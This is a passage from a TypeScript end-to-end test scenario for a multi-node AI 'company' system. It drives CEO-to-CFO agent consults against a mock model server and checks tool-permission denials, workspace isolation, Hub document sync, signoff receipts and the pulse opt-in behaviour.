/**
 * S1 keyless two-node scenario (called by the preset lane so the 20-smoke cap
 * stays intact): real dev:team (CEO+CFO) + scripted Anthropic SSE model drives
 * CEO -> cfo tool -> HTTP -> CFO duty session. It proves the public routing,
 * allowlist/workspace-fence denials, turn attribution/prefix and duty metadata.
 *
 * Not a replacement for: real-model certification, restart recovery, remote
 * cancel, or the Hub (S2+).
 */
import { spawn, type ChildProcess } from 'node:child_process'
import { createServer, type Server } from 'node:http'
import { existsSync, mkdirSync, mkdtempSync, readFileSync, statSync, writeFileSync } from 'node:fs'
import { createRequire } from 'node:module'
import { dirname, join } from 'node:path'
import {
  dutySessionId,
  dutySessionTitle,
  dutyWorkspaceTitle,
  type DutyThreadIdentity,
} from '../../../packages/company-pack/src/host/company-node/duty-sessions.ts'
import { isRoleId } from '../../../packages/company-pack/src/lib/shared/role-copy.ts'
import { companyCookie, companyRpc } from '../../../tools/lib/probe/probe-web.ts'
import {
  readEnvValueFromHome,
  readZstdSessionEvents,
  stopProcessGracefully,
} from '../../../tools/drivers/team-scenario-helpers.ts'

interface TeamNode {
  readonly role: string
  readonly port: number
  readonly url: string
  readonly home: string
  readonly workspace: string
  readonly dutyWorkspace: string
  readonly logFile: string
}

interface TeamHubInfo {
  readonly url: string
  readonly companyId: string
  readonly dbPath: string
}

interface TeamManifest {
  readonly nodes?: TeamNode[]
  readonly hub?: TeamHubInfo
}

interface SessionLogEvent {
  readonly type?: unknown
  readonly data?: {
    readonly name?: unknown
    readonly callId?: unknown
    readonly outcome?: unknown
    readonly message?: {
      readonly toolCallId?: unknown
      readonly isError?: unknown
      readonly content?: unknown
    }
    readonly reason?: { readonly kind?: unknown }
  }
}

interface WorkspaceRegistryFile {
  readonly tables?: {
    readonly workspaces?: { readonly [id: string]: { readonly path?: unknown; readonly title?: unknown } }
  }
}

interface DutyProjectionCache {
  readonly record?: {
    readonly identity?: { readonly cwd?: unknown }
    readonly rows?: {
      readonly title?: { readonly val?: unknown }
      readonly agentPreset?: { readonly val?: unknown }
      readonly approvalState?: { readonly val?: { readonly policy?: unknown } }
      readonly workingDirectory?: { readonly val?: unknown }
    }
  }
}

interface ToolResult {
  readonly name: string
  readonly isError: boolean
  readonly text: string
}

interface ScenarioMockState {
  ceoIssued: boolean
  ceoS3Issued: boolean
  ceoFinalSeen: boolean
  dutyStep: number
  s3Stage: 'idle' | 'asked' | 'answered'
  s3PendingReturned: boolean
  signoffIssuedSlugs: Set<string>
  actions: string[]
  dutyPaths: {
    readonly allowedRead: string
    readonly writeProbe: string
    readonly editCanary: string
    readonly ownerCanary: string
    readonly ownerWorkspace: string
    readonly draftPath?: string
  } | undefined
}

export interface CompanyNodeScenarioResult {
  readonly base: string
  readonly ceoSessionId: string
  readonly dutySessionId: string
  readonly denials: string[]
  readonly allowedRead: boolean
  readonly title: string
  readonly s3?: {
    readonly questionCallId: string
    readonly noticeId: string
  }
}

export interface CompanyNodeScenarioOptions {
  readonly hub?: boolean
  readonly s3?: boolean
}

interface ScenarioWsLike {
  on(event: 'open', listener: () => void): void
  on(event: 'message', listener: (raw: Buffer | string) => void): void
  on(event: 'error', listener: (err: Error) => void): void
  send(data: string): void
  close(): void
}

async function connectApprovalAnswerer(
  root: string,
  node: TeamNode,
  cookie: string,
  origin: string,
  rpc: (endpoint: string, args: Record<string, unknown>) => Promise<unknown>,
): Promise<{ close(): void }> {
  const WsCtor = createRequire(join(root, 'vendor/dsh/package.json'))('ws') as new (
    url: string,
    options: { readonly headers: Readonly<Record<string, string>> },
  ) => ScenarioWsLike
  const ws = new WsCtor(`ws://127.0.0.1:${String(node.port)}/api/remote.mux`, {
    headers: { Cookie: cookie, Origin: origin },
  })
  let clientId: string | undefined
  await new Promise<void>((resolveReady, rejectReady) => {
    const timer = setTimeout(() => { rejectReady(new Error('company-node scenario: $events stream ready timeout')) }, 10_000)
    ws.on('error', (err) => {
      clearTimeout(timer)
      rejectReady(err)
    })
    ws.on('open', () => {
      ws.send(JSON.stringify({
        type: 'open',
        streamId: 'events-1',
        endpoint: '$events',
        payload: { args: {} },
      }))
    })
    ws.on('message', (raw) => {
      const text = typeof raw === 'string' ? raw : raw.toString('utf8')
      let msg: {
        readonly type?: unknown
        readonly streamId?: unknown
        readonly value?: {
          readonly type?: unknown
          readonly clientId?: unknown
          readonly event?: unknown
          readonly eventId?: unknown
        }
      }
      try { msg = JSON.parse(text) as typeof msg } catch { return }
      if (msg.type !== 'item' || msg.streamId !== 'events-1' || msg.value === undefined) return
      if (msg.value.type === 'ready' && typeof msg.value.clientId === 'string') {
        clientId = msg.value.clientId
        clearTimeout(timer)
        resolveReady()
        return
      }
      if (
        msg.value.type === 'waterfall'
        && msg.value.event === 'approval/request'
        && typeof msg.value.eventId === 'string'
        && clientId !== undefined
      ) {
        void rpc('$events/result', {
          clientId,
          eventId: msg.value.eventId,
          outcome: { kind: 'result', value: 'allowed-once' },
        })
      }
    })
  })
  return { close: () => { ws.close() } }
}

const sleep = async (ms: number): Promise<void> => { await new Promise(resolve => setTimeout(resolve, ms)) }

export async function runCompanyNodeScenario(
  root: string,
  options: CompanyNodeScenarioOptions = {},
): Promise<CompanyNodeScenarioResult> {
  mkdirSync(join(root, 'runtime/e2e/team-sim'), { recursive: true })
  const base = mkdtempSync(join(root, 'runtime/e2e/team-sim/company-node-'))
  const state: ScenarioMockState = {
    ceoIssued: false,
    ceoS3Issued: false,
    ceoFinalSeen: false,
    dutyStep: 0,
    s3Stage: 'idle',
    s3PendingReturned: false,
    signoffIssuedSlugs: new Set<string>(),
    actions: [],
    dutyPaths: undefined,
  }
  const server = await createScenarioMock(state)
  const address = server.address()
  if (address === null || typeof address === 'string') throw new Error('company-node scenario: mock server has no port')
  const mockPort = address.port
  const teamArgs = [
    '--import', 'tsx/esm',
    join(root, 'tools/dev/team.ts'),
    '--base', base,
  ]
  if (options.hub === true) teamArgs.push('--with-hub', '--roles', 'ceo,cfo,cmo', '--draft-roles', 'cfo')
  const child = spawn(process.execPath, teamArgs, {
    cwd: root,
    env: {
      ...process.env,
      DEEPSEEK_BASE_URL: `http://127.0.0.1:${String(mockPort)}/v1`,
      DEEPSEEK_API_KEY: 'mock',
      DSH_TELEMETRY_DISABLED: '1',
    },
    stdio: ['ignore', 'pipe', 'pipe'],
  })
  let teamOutput = ''
  const capture = (chunk: Buffer | string): void => {
    teamOutput += String(chunk)
    if (teamOutput.length > 400_000) teamOutput = teamOutput.slice(-200_000)
  }
  child.stdout.on('data', capture)
  child.stderr.on('data', capture)
  let stopped = false
  let s3QuestionCallId: string | undefined
  let s3NoticeId: string | undefined
  try {
    const ready = await waitForTeamReady(child, () => teamOutput, () => stopped)
    if (!ready) throw new Error(`company-node scenario: dev:team did not print TEAM_READY\n${teamOutput.slice(-4000)}`)
    const manifest = JSON.parse(readFileSync(join(base, 'team.json'), 'utf8')) as TeamManifest
    const nodes = manifest.nodes ?? []
    const ceo = nodes.find(node => node.role === 'ceo')
    const cfo = nodes.find(node => node.role === 'cfo')
    if (ceo === undefined || cfo === undefined) throw new Error('company-node scenario: team.json lacks ceo/cfo')
    if (options.hub === true && manifest.hub === undefined) throw new Error('company-node scenario: team.json lacks hub')
    assertMode600(join(ceo.home, '.env'))
    assertMode600(join(cfo.home, '.env'))

    const ownerCanary = join(cfo.workspace, 'owner-private-canary.txt')
    const editCanary = join(cfo.dutyWorkspace, 'duty-edit-canary.txt')
    const writeProbe = join(cfo.dutyWorkspace, 'duty-write-probe.txt')
    writeFileSync(ownerCanary, 'OWNER-PRIVATE-CANARY\n')
    writeFileSync(editCanary, 'ORIGINAL\n')
    state.dutyPaths = {
      allowedRead: join(cfo.dutyWorkspace, '.dsh-company', 'kb', 'company.md'),
      writeProbe,
      editCanary,
      ownerCanary,
      ownerWorkspace: cfo.workspace,
      ...(options.hub === true
        ? { draftPath: join(cfo.dutyWorkspace, '.dsh-company', 'deliverables', '2026-hub-sync', 'drafts', 'cfo.md') }
        : {}),
    }

    const failures: string[] = []
    type Rpc = (endpoint: string, args: Record<string, unknown>) => Promise<unknown>
    const rpcHandleFor = async (node: TeamNode): Promise<{ readonly rpc: Rpc; readonly cookie: string; readonly origin: string }> => {
      const nodeUrl = new URL(node.url)
      const nodeToken = nodeUrl.searchParams.get('token')
      if (nodeToken === null) throw new Error(`company-node scenario: ${node.role} URL lacks token`)
      const cookie = await companyCookie({ fetch: globalThis.fetch, base: nodeUrl.origin, token: nodeToken, onEmptyCookie: 'throw' })
      const factory = companyRpc({ fetch: globalThis.fetch, base: nodeUrl.origin, cookie, prefix: 'company-node-', dumpBodyOnError: true })
      return { rpc: (endpoint, args) => factory(endpoint, args), cookie, origin: nodeUrl.origin }
    }
    const rpcFor = async (node: TeamNode): Promise<Rpc> => (await rpcHandleFor(node)).rpc
    const ceoRpc = await rpcFor(ceo)
    const cfoHandle = await rpcHandleFor(cfo)
    const cfoRpc = cfoHandle.rpc
    const checkRoleIsolation = async (node: TeamNode, rpc: Rpc): Promise<void> => {
      const roster = await rpc('agentPresets/list', {}) as {
        presets?: readonly { readonly id?: unknown; readonly isDefault?: unknown; readonly broken?: unknown }[]
      }
      const roleRows = (roster.presets ?? []).filter(row => typeof row.id === 'string' && isRoleId(row.id))
      if (roleRows.length !== 1 || roleRows[0]?.id !== node.role) {
        failures.push(`${node.role} role presets not isolated: ${roleRows.map(row => String(row.id)).join(',')}`)
      }
      if (!roleRows.some(row => row.id === node.role && row.isDefault === true)) {
        failures.push(`${node.role} default agent preset is not self`)
      }
      if (roleRows.some(row => row.id === node.role && row.broken !== undefined)) {
        failures.push(`${node.role} own preset is broken`)
      }
    }
    await checkRoleIsolation(ceo, ceoRpc)
    await checkRoleIsolation(cfo, cfoRpc)
    const created = (await ceoRpc('session/create', { request: { cwd: ceo.workspace, agentPreset: 'ceo' } })) as { sessionId?: unknown }
    if (typeof created.sessionId !== 'string' || created.sessionId === '') {
      throw new Error(`company-node scenario: session/create lacked sessionId: ${JSON.stringify(created)}`)
    }
    const ceoSessionId = created.sessionId
    const dutyId = String(dutySessionId({ self: 'cfo', from: 'ceo', threadKey: ceoSessionId }, 1))
    await ceoRpc('session/prompt', {
      request: {
        requestId: `company-node-${Date.now()}`,
        sessionId: ceoSessionId,
        mode: 'queue',
        content: [{ type: 'text', text: '请真实调用 CFO 工具，评估给 ACME 20% 折扣是否可行，并返回非终局意见。' }],
        clientTimeZone: 'Asia/Shanghai',
      },
    })
    const deadline = Date.now() + 90_000
    while (!state.ceoFinalSeen) {
      if (Date.now() >= deadline) throw new Error(`company-node scenario: CEO did not receive a prefixed CFO answer; actions=${state.actions.join(', ')}`)
      await sleep(250)
    }

    if (options.hub === true) {
      const hub = manifest.hub
      if (hub === undefined) throw new Error('company-node scenario: hub missing')
      const ceoHubToken = readEnvValue(ceo.home, 'COMPANY_HUB_TOKEN')
      const cfoHubToken = readEnvValue(cfo.home, 'COMPANY_HUB_TOKEN')
      const inbox = await hubRequest(`${hub.url}/messages?since=0&wait=0`, cfoHubToken, 'GET')
      const inboxBody = inbox.body as {
        readonly messages?: readonly {
          readonly kind?: unknown
          readonly fromSeat?: unknown
          readonly toSeat?: unknown
          readonly state?: unknown
        }[]
      }
      const consult = inboxBody.messages?.find(message =>
        message.kind === 'consult' && message.fromSeat === 'ceo' && message.toSeat === 'cfo')
      if (consult === undefined) failures.push('Hub did not carry the CEO→CFO consult')
      else if (consult.state !== 'acked') failures.push(`Hub consult state is not acked: ${String(consult.state)}`)

      const hubDocPath = '.dsh-company/deliverables/2026-hub-sync/drafts/cfo.md'
      const dutyDraft = join(cfo.dutyWorkspace, hubDocPath)
      if (!existsSync(dutyDraft) || readFileSync(dutyDraft, 'utf8') !== 'CFO-DRAFT-WRITTEN\n') {
        failures.push('duty draft write did not land in the duty workspace')
      }
      const pushedByDuty = await waitUntil(async () => {
        try {
          const response = await hubRequest(
            `${hub.url}/docs/${encodeURIComponent(hubDocPath)}`,
            cfoHubToken,
            'GET',
          )
          const body = response.body as { readonly doc?: { readonly text?: unknown } }
          return response.status === 200 && body.doc?.text === 'CFO-DRAFT-WRITTEN\n'
        } catch {
          return false
        }
      }, 20_000)
      if (!pushedByDuty) failures.push('duty draft did not push to Hub')
      const stale = await hubRequest(
        `${hub.url}/docs/${encodeURIComponent(hubDocPath)}`,
        cfoHubToken,
        'PUT',
        { text: 'STALE' },
        { 'if-match': '0' },
      )
      if (stale.status !== 409) failures.push(`Hub docs stale PUT did not 409: ${String(stale.status)}`)
      const synced = await waitUntil(() => nodes.every(node => [node.workspace, node.dutyWorkspace].every((workspace) => {
        const file = join(workspace, hubDocPath)
        return existsSync(file) && readFileSync(file, 'utf8') === 'CFO-DRAFT-WRITTEN\n'
      })), 20_000)
      if (!synced) failures.push('Hub docs did not sync to all three node projections')

      const ceoInterfacePath = '.dsh-company/kb/ceo/interface.md'
      const localInterface = join(ceo.workspace, ceoInterfacePath)
      mkdirSync(dirname(localInterface), { recursive: true })
      writeFileSync(localInterface, 'CEO-INTERFACE-LOCAL')
      const pushed = await waitUntil(async () => {
        try {
          const response = await hubRequest(
            `${hub.url}/docs/${encodeURIComponent(ceoInterfacePath)}`,
            ceoHubToken,
            'GET',
          )
          const body = response.body as { readonly doc?: { readonly text?: unknown } }
          return response.status === 200 && body.doc?.text === 'CEO-INTERFACE-LOCAL'
        } catch {
          return false
        }
      }, 20_000)
      if (!pushed) failures.push('CEO local interface.md did not push to Hub')
    }

    if (options.s3 === true) {
      const hub = manifest.hub
      if (hub === undefined) throw new Error('company-node scenario: s3 requires hub')
      const ceoToken = readEnvValue(ceo.home, 'COMPANY_HUB_TOKEN')
      const cmoNode = nodes.find(node => node.role === 'cmo')
      const cmoToken = cmoNode === undefined ? '' : readEnvValue(cmoNode.home, 'COMPANY_HUB_TOKEN')
      const cmoRpc = cmoNode === undefined ? undefined : await rpcFor(cmoNode)
      // Go through CEO's real company-node provider so outboundConsult is registered for BUG-807 owner-answer correlation.
      await ceoRpc('session/prompt', {
        request: {
          requestId: `company-node-s3-${Date.now()}`,
          sessionId: ceoSessionId,
          mode: 'queue',
          content: [{ type: 'text', text: 'TRIGGER-S3-CONSULT: 请调用 CFO 工具并等待其本人签核答复。' }],
          clientTimeZone: 'Asia/Shanghai',
        },
      })
      let questionCallId: string | undefined
      const discovered = await waitUntil(async () => {
        if (!state.s3PendingReturned) return false
        try {
          const projection = await cfoRpc('session/projections', { request: { sessionId: dutyId } }) as {
            readonly values?: {
              readonly userQuestions?: {
                readonly active?: readonly {
                  readonly callId?: unknown
                  readonly state?: unknown
                  readonly questions?: readonly {
                    readonly id?: unknown
                    readonly options?: readonly { readonly label?: unknown }[]
                  }[]
                }[]
              }
            }
          }
          const active = (projection.values?.userQuestions?.active ?? [])
            .find(question => question.state === 'continued')
          if (active?.callId === undefined || typeof active.callId !== 'string') return false
          questionCallId = active.callId
          const question = active.questions?.[0]
          const optionLabel = question?.options?.[0]?.label
          if (typeof question?.id !== 'string' || typeof optionLabel !== 'string') return false
          state.s3Stage = 'answered'
          const accepted = await cfoRpc('userQuestions/answer', {
            agentId: dutyId,
            callId: active.callId,
            answer: { answers: [{ id: question.id, selected: [optionLabel] }] },
          })
          if (accepted !== true) {
            state.s3Stage = 'asked'
            return false
          }
          s3QuestionCallId = active.callId
          return true
        } catch {
          return false
        }
      }, 30_000)
      if (!discovered || questionCallId === undefined) {
        state.s3Stage = 'asked'
        failures.push('S3 owner question was not discovered/answered through session projections')
      }
      const noticed = await waitUntil(async () => {
        try {
          const inbox = await hubRequest(`${hub.url}/messages?since=0&wait=0`, ceoToken, 'GET')
          const messages = (inbox.body as {
            readonly messages?: readonly { readonly id?: unknown; readonly kind?: unknown; readonly body?: unknown }[]
          }).messages ?? []
          const notice = messages.find(message =>
            message.kind === 'notice' && typeof message.body === 'string' && message.body.includes('CFO-OWNER-CONFIRMED'))
          if (notice?.id !== undefined && typeof notice.id === 'string') s3NoticeId = notice.id
          return notice !== undefined
        } catch {
          return false
        }
      }, 30_000)
      if (!noticed) failures.push('S3 owner answer did not produce a CEO Hub notice')
      await waitUntil(() => {
        try { return JSON.stringify(readSessionEvents(ceo.home, ceoSessionId)).includes('CFO-OWNER-CONFIRMED') } catch { return false }
      }, 20_000)

      // ── Part 2 (2B-1..2B-4) end-to-end checks on the live 3-node Hub stack ──
      const execCmd = async (rpc: Rpc, agentId: string, line: string): Promise<{ readonly kind?: string; readonly text?: string }> => {
        const res = await rpc('commands/execute', { agentId, line, submittedAttachments: [] }) as {
          readonly result?: { readonly kind?: string; readonly text?: string }
        } | undefined
        return res?.result ?? {}
      }
      const cfoCreated = (await cfoRpc('session/create', { request: { cwd: cfo.workspace, agentPreset: 'cfo' } })) as { sessionId?: unknown }
      const cfoRootId = typeof cfoCreated.sessionId === 'string' ? cfoCreated.sessionId : ''
      if (cfoRootId === '') failures.push('Part2: failed to create CFO root session')

      if (cfoRootId !== '') {
        // 2B-1: opt-in interface.md + multi-node seat gate
        const enact1 = await execCmd(cfoRpc, cfoRootId, '/cultivation enact cfo Public margin rule :: SECRET-BODY-1')
        const enact2 = await execCmd(cfoRpc, cfoRootId, '/cultivation enact cfo Private internal rule :: SECRET-BODY-2')
        if (enact1.kind !== 'success' || enact2.kind !== 'success') {
          failures.push(`2B-1 enact failed: ${JSON.stringify([enact1, enact2])}`)
        }
        const rec1 = /([0-9]{8}-[0-9]{6}-[a-z0-9]+)/i.exec(enact1.text ?? '')?.[1]
        if (rec1 === undefined) failures.push(`2B-1 missing record id from enact: ${String(enact1.text)}`)
        else {
          const shared = await execCmd(cfoRpc, cfoRootId, `/cultivation share ${rec1} on`)
          if (shared.kind !== 'success') failures.push(`2B-1 share failed: ${String(shared.text)}`)
        }
        const crossEnact = await execCmd(ceoRpc, ceoSessionId, '/cultivation enact cfo Cross seat attempt')
        if (crossEnact.kind !== 'error') failures.push('2B-1 CEO cross-seat enact was not rejected')
        const cfoInterfaceOnCeo = join(ceo.workspace, '.dsh-company/kb/cfo/interface.md')
        const interfaceSynced = await waitUntil(() => (
          existsSync(cfoInterfaceOnCeo)
          && readFileSync(cfoInterfaceOnCeo, 'utf8').includes('Public margin rule')
        ), 20_000)
        if (!interfaceSynced) failures.push('2B-1 CFO interface.md did not sync to CEO workspace')
        else {
          const text = readFileSync(cfoInterfaceOnCeo, 'utf8')
          if (!text.includes('adoptedRules: 2')) failures.push(`2B-1 interface.md count mismatch: ${text}`)
          if (text.includes('Private internal rule') || text.includes('SECRET-BODY')) {
            failures.push('2B-1 interface.md leaked unchecked title or body')
          }
        }

        // 2B-2: structured suggestion (chairmanPinned) + receipt + non-waking duty-correct
        const suggested = await execCmd(ceoRpc, ceoSessionId, '/cultivation suggest cfo Always quote gross margin :: Check policy floor')
        if (suggested.kind !== 'success') failures.push(`2B-2 suggest failed: ${String(suggested.text)}`)
        const cfoInboxPath = join(cfo.workspace, '.dsh-company/collaboration-inbox.json')
        let localSuggestionId: string | undefined
        const gotSuggestion = await waitUntil(() => {
          if (!existsSync(cfoInboxPath)) return false
          try {
            const inbox = JSON.parse(readFileSync(cfoInboxPath, 'utf8')) as {
              readonly suggestions?: readonly { readonly chairmanPinned?: boolean; readonly localRecordId?: string }[]
            }
            const item = inbox.suggestions?.find(s => s.chairmanPinned === true && typeof s.localRecordId === 'string')
            if (item?.localRecordId !== undefined) localSuggestionId = item.localRecordId
            return item !== undefined
          } catch { return false }
        }, 20_000)
        if (!gotSuggestion || localSuggestionId === undefined) failures.push('2B-2 CEO suggestion did not reach CFO inbox')
        else {
          const adopted = await execCmd(cfoRpc, cfoRootId, `/cultivation adopt ${localSuggestionId}`)
          if (adopted.kind !== 'success') failures.push(`2B-2 CFO adopt failed: ${String(adopted.text)}`)
          const ceoInboxPath = join(ceo.workspace, '.dsh-company/collaboration-inbox.json')
          const receiptOk = await waitUntil(() => {
            if (!existsSync(ceoInboxPath)) return false
            try {
              const inbox = JSON.parse(readFileSync(ceoInboxPath, 'utf8')) as {
                readonly outboundSuggestions?: readonly { readonly status?: string }[]
              }
              return inbox.outboundSuggestions?.some(item => item.status === 'adopted') === true
            } catch { return false }
          }, 20_000)
          if (!receiptOk) failures.push('2B-2 suggestion adoption receipt did not reach CEO inbox')
        }
        let targetConsultId: string | undefined
        await waitUntil(() => {
          if (!existsSync(cfoInboxPath)) return false
          try {
            const inbox = JSON.parse(readFileSync(cfoInboxPath, 'utf8')) as {
              readonly dutyAnswered?: readonly { readonly dutySessionId?: string; readonly consultId?: string }[]
            }
            const hit = inbox.dutyAnswered?.find(row => row.dutySessionId === dutyId && typeof row.consultId === 'string')
            if (hit?.consultId !== undefined) targetConsultId = hit.consultId
            return hit !== undefined
          } catch { return false }
        }, 10_000)
        // Bare dutyId must be rejected when multiple consults share the same duty session (BUG-779).
        const ambiguousCorrect = await execCmd(cfoRpc, cfoRootId, `/cultivation duty-correct ${dutyId} :: Ambiguous check`)
        if (ambiguousCorrect.kind !== 'error') failures.push(`2B-2 ambiguous duty-correct was not rejected: ${String(ambiguousCorrect.text)}`)
        const corrected = await execCmd(
          cfoRpc,
          cfoRootId,
          `/cultivation duty-correct ${targetConsultId ?? dutyId} :: Margin floor updated to 32%`,
        )
        if (corrected.kind !== 'success') failures.push(`2B-2 duty-correct failed: ${String(corrected.text)}`)
        const ceoInboxPath = join(ceo.workspace, '.dsh-company/collaboration-inbox.json')
        const correctionSynced = await waitUntil(() => {
          if (!existsSync(ceoInboxPath)) return false
          try {
            const inbox = JSON.parse(readFileSync(ceoInboxPath, 'utf8')) as {
              readonly corrections?: readonly { readonly text?: string }[]
            }
            return inbox.corrections?.some(item => item.text?.includes('Margin floor updated to 32%') === true) === true
          } catch { return false }
        }, 20_000)
        if (!correctionSynced) failures.push('2B-2 duty-correction notice did not reach CEO inbox')

        // 2B-3: /deliverables audit seat gate + request-signoff + per-deliverable non-overwrite path
        const cfoAudit = await execCmd(cfoRpc, cfoRootId, '/deliverables audit .dsh-company/deliverables/x/final.md true')
        if (cfoAudit.kind !== 'error') failures.push('2B-3 CFO /deliverables audit was not rejected')
        const reqAlpha = await execCmd(ceoRpc, ceoSessionId, '/deliverables request-signoff cfo Margin line --slug=alpha-deal :: Approve alpha')
        const reqBeta = await execCmd(ceoRpc, ceoSessionId, '/deliverables request-signoff cfo Margin line --slug=beta-deal :: Approve beta')
        if (reqAlpha.kind !== 'success' || reqBeta.kind !== 'success') {
          failures.push(`2B-3 request-signoff failed: ${JSON.stringify([reqAlpha, reqBeta])}`)
        }
        const gotSignoffReqs = await waitUntil(() => {
          if (!existsSync(cfoInboxPath)) return false
          try {
            const inbox = JSON.parse(readFileSync(cfoInboxPath, 'utf8')) as {
              readonly signoffRequests?: readonly { readonly deliverableSlug?: string }[]
            }
            const slugs = new Set((inbox.signoffRequests ?? []).map(item => item.deliverableSlug))
            return slugs.has('alpha-deal') && slugs.has('beta-deal')
          } catch { return false }
        }, 20_000)
        if (!gotSignoffReqs) failures.push('2B-3 signoff-request notices did not arrive in CFO inbox')

        const seqBeforeSignoff = existsSync(ceoInboxPath)
          ? ((JSON.parse(readFileSync(ceoInboxPath, 'utf8')) as { readonly lastNoticeSeq?: number }).lastNoticeSeq ?? 0)
          : 0
        // Answer real approval/request waterfall frames over DSH $events mux (BUG-817: cancelled never writes signoff files).
        const approver = await connectApprovalAnswerer(root, cfo, cfoHandle.cookie, cfoHandle.origin, cfoRpc)
        try {
          for (const slug of ['alpha-deal', 'beta-deal']) {
            const signoffSession = (await cfoRpc('session/create', { request: { cwd: cfo.workspace, agentPreset: 'cfo' } })) as { sessionId?: unknown }
            const signoffSid = typeof signoffSession.sessionId === 'string' ? signoffSession.sessionId : cfoRootId
            await cfoRpc('session/prompt', {
              request: {
                requestId: `company-node-signoff-${slug}-${Date.now()}`,
                sessionId: signoffSid,
                mode: 'queue',
                content: [{ type: 'text', text: `SIGNOFF-E2E [deliverable: ${slug}] review and sign.` }],
                clientTimeZone: 'Asia/Shanghai',
              },
            })
            const decided = await waitUntil(() => (
              readZstdSessionEvents<SessionLogEvent>(cfo.home, signoffSid).some(
                ev => ev.type === 'approval/decided' && ev.data?.outcome === 'allowed-once',
              )
            ), 20_000)
            if (!decided) failures.push(`2B-3 approval/decided allowed-once did not fire for ${slug}`)
            const targetFile = join(ceo.workspace, `.dsh-company/deliverables/${slug}/signoffs/cfo.md`)
            const synced = await waitUntil(() => (
              existsSync(targetFile) && readFileSync(targetFile, 'utf8').includes(`- deliverable: ${slug}`)
            ), 25_000)
            if (!synced) failures.push(`2B-3 per-deliverable signoff ${slug} did not sync to CEO workspace`)
          }
        } finally {
          approver.close()
        }
        const receiptsOk = await waitUntil(() => {
          if (!existsSync(ceoInboxPath)) return false
          try {
            const inbox = JSON.parse(readFileSync(ceoInboxPath, 'utf8')) as {
              readonly lastNoticeSeq?: number
            }
            return typeof inbox.lastNoticeSeq === 'number' && inbox.lastNoticeSeq > seqBeforeSignoff
          } catch { return false }
        }, 20_000)
        if (!receiptsOk) failures.push('2B-3 CEO collaboration-inbox did not advance after signoff-receipt')
        const hubReceiptsOk = await waitUntil(async () => {
          try {
            const inbox = await hubRequest(`${hub.url}/messages?since=0&wait=0`, ceoToken, 'GET')
            const messages = (inbox.body as {
              readonly messages?: readonly { readonly kind?: unknown; readonly body?: unknown }[]
            }).messages ?? []
            const hits = messages.filter(m => m.kind === 'notice' && typeof m.body === 'string' && m.body.includes('"signoff-receipt"'))
            return hits.some(m => String(m.body).includes('alpha-deal')) && hits.some(m => String(m.body).includes('beta-deal'))
          } catch { return false }
        }, 20_000)
        if (!hubReceiptsOk) failures.push('2B-3 signoff-receipt notices for alpha-deal/beta-deal did not reach CEO Hub inbox')
        // Verify non-waking notices (suggestion-receipt, duty-correction, signoff-receipt) never triggered extra CEO model turns.
        const ceoPostCheckEvents = readZstdSessionEvents<SessionLogEvent>(ceo.home, ceoSessionId)
        const ceoPostText = JSON.stringify(ceoPostCheckEvents)
        if (ceoPostText.includes('Margin floor updated to 32%') || ceoPostText.includes('"signoff-receipt"')) {
          failures.push('2B-2/2B-3 non-waking notice leaked into CEO model session log')
        }

        // 2B-4: voluntary pulse opt-in (404 -> 200 metadata only -> 403 non-opted-in -> 404)
        const pulseInit = await hubRequest(`${hub.url}/pulse`, ceoToken, 'GET')
        if (pulseInit.status !== 404) failures.push(`2B-4 expected initial /pulse 404, got ${String(pulseInit.status)}`)
        const ceoOptIn = await execCmd(ceoRpc, ceoSessionId, '/company-settings pulse on')
        const cfoOptIn = await execCmd(cfoRpc, cfoRootId, '/company-settings pulse on')
        if (ceoOptIn.kind !== 'success' || cfoOptIn.kind !== 'success') {
          failures.push(`2B-4 pulse on failed: ${JSON.stringify([ceoOptIn, cfoOptIn])}`)
        }
        const pulseOn = await hubRequest(`${hub.url}/pulse`, ceoToken, 'GET')
        if (pulseOn.status !== 200) failures.push(`2B-4 expected /pulse 200 after opt-in, got ${String(pulseOn.status)}`)
        else {
          const pulseText = JSON.stringify(pulseOn.body)
          if (pulseText.includes('SECRET-BODY') || pulseText.includes('Approve alpha') || pulseText.includes('deliverables/')) {
            failures.push('2B-4 /pulse response leaked secret text or deliverable path')
          }
          type PulsePayload = { readonly pulse?: { readonly seats?: readonly { readonly seat?: string }[] } }
          const pulseSeats = ((pulseOn.body as PulsePayload).pulse?.seats ?? []).map(item => item.seat)
          if (!pulseSeats.includes('ceo') || !pulseSeats.includes('cfo') || pulseSeats.includes('cmo')) {
            failures.push(`2B-4 unexpected pulse seats: ${pulseSeats.join(',')}`)
          }
        }
        const ceoPulseFile = join(ceo.workspace, '.dsh-company/collaboration-pulse.json')
        if (!existsSync(ceoPulseFile) || !readFileSync(ceoPulseFile, 'utf8').includes('"enabled": true')) {
          failures.push('2B-4 CEO collaboration-pulse.json was not written with enabled=true')
        }
        if (cmoToken !== '' && cmoRpc !== undefined) {
          const cmoDenied = await hubRequest(`${hub.url}/pulse`, cmoToken, 'GET')
          if (cmoDenied.status !== 403) failures.push(`2B-4 expected non-opted-in cmo 403, got ${String(cmoDenied.status)}`)
        }
        await execCmd(ceoRpc, ceoSessionId, '/company-settings pulse off')
        await execCmd(cfoRpc, cfoRootId, '/company-settings pulse off')
        const pulseOff = await hubRequest(`${hub.url}/pulse`, ceoToken, 'GET')
        if (pulseOff.status !== 404) failures.push(`2B-4 expected /pulse 404 after opt-out, got ${String(pulseOff.status)}`)
      }
    }

    await stopTeam(child)
    stopped = true
    await sleep(250)
    const identity: DutyThreadIdentity = { self: 'cfo', from: 'ceo', threadKey: ceoSessionId }
    const ceoEvents = readSessionEvents(ceo.home, ceoSessionId)
    const ceoText = JSON.stringify(ceoEvents)
    const dutyEvents = readSessionEvents(cfo.home, dutyId)
    const results = collectToolResults(dutyEvents)
    const denials = ['web_fetch', 'request_signoff', 'write', 'edit', 'present']
    const denied = denials.filter(name => results.some(result =>
      result.name === name
      && result.isError
      && (result.text.includes('unavailable in a duty consult')
        || result.text.includes('Draft duty writes are limited'))))
    const allowedRead = results.some(result => result.name === 'read' && !result.isError)
    const ownerReadDenied = results.some(result => result.name === 'read' && result.isError)
    const globDenied = results.some(result => result.name === 'glob' && result.isError)
    const turnCompleted = dutyEvents.some(event => event.type === 'turn/end'
      && event.data?.reason?.kind === 'completed')
    if (denied.length !== denials.length) failures.push(`expected denials for ${denials.join(',')}; got ${denied.join(',')}`)
    if (results.filter(result => result.name === 'read' && !result.isError).length === 0) failures.push('allowed shared read was not granted')
    if (!ownerReadDenied) failures.push('owner-workspace read was not denied')
    if (!globDenied) failures.push('owner-workspace glob was not denied')
    if (!turnCompleted) failures.push('duty turn did not end completed')
